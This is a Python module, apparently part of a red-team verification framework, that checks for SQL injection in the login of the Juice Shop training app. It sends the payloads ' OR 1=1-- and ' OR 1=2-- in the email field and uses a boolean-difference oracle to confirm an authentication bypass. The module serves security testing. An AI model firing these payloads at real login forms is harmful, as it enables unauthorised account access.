"""Blind SQL injection on the Juice Shop login (Y-06).

Juice Shop's `POST /rest/user/login` is injectable in the `email` field: `' OR 1=1--`
logs in as the first user. We send a true-condition and a false-condition payload and let
`BooleanDiffOracle` decide from the difference (the true one returns an auth token, the
false one does not). Timing is only added as corroboration when boolean already verified;
it can never carry a verdict on its own.
"""

from dataclasses import replace

from red.adapters.http import HttpResult, HttpTool
from red.lab import JUICE_SHOP
from red.verify.export_gate import keep
from red.verify.oracle import Candidate, Proof, Verdict, VerifiedFinding
from red.verify.oracles.boolean_diff import BooleanDiffOracle
from red.verify.oracles.timing import TimingOracle

LOGIN_PATH = "/rest/user/login"
TRUE_PAYLOAD = "' OR 1=1--"
FALSE_PAYLOAD = "' OR 1=2--"


def _has_auth_token(result: HttpResult) -> object:
    """Login signal: a 200 that mentions an authentication token vs anything else."""
    return result.status == 200 and "authentication" in result.text.lower()


def judge_login(
    true_result: HttpResult, false_result: HttpResult, *,
    timing: tuple[list[float], list[float], float] | None = None,
) -> tuple[Verdict, Proof]:
    """Pure decision, so a test can drive it with fixed responses and no network.

    `timing` is (baseline_ms, injected_ms, delay_ms); used only to annotate a verdict the
    boolean oracle already reached.
    """
    verdict, proof = BooleanDiffOracle(
        true_result, false_result, signal=_has_auth_token,
        requests=[
            {"method": "POST", "path": LOGIN_PATH, "note": f"email={TRUE_PAYLOAD}"},
            {"method": "POST", "path": LOGIN_PATH, "note": f"email={FALSE_PAYLOAD}"},
        ],
    ).judge()
    if verdict is Verdict.VERIFIED and timing is not None:
        baseline_ms, injected_ms, delay_ms = timing
        t_verdict, t_proof = TimingOracle(baseline_ms, injected_ms, delay_ms=delay_ms).judge()
        proof = replace(proof, observed=f"{proof.observed}; timing[{t_verdict.value}]: {t_proof.observed}")
    return verdict, proof


def _candidate(url: str) -> Candidate:
    return Candidate(
        domain="web_session",
        title="Blind SQL injection in login",
        cwe_id="CWE-89",
        stride_category="Tampering",
        mitre_technique_id="T1190",
        target=url,
        severity="critical",
    )


def run(http: HttpTool, *, base_url: str = JUICE_SHOP) -> VerifiedFinding | None:
    """Live attempt against a target. Returns a finding only if the oracle verifies it."""
    url = base_url.rstrip("/") + LOGIN_PATH
    true_result = http.request("POST", url, json={"email": TRUE_PAYLOAD, "password": "x"})
    false_result = http.request("POST", url, json={"email": FALSE_PAYLOAD, "password": "x"})
    verdict, proof = judge_login(true_result, false_result)
    return keep(_candidate(url), verdict, proof)
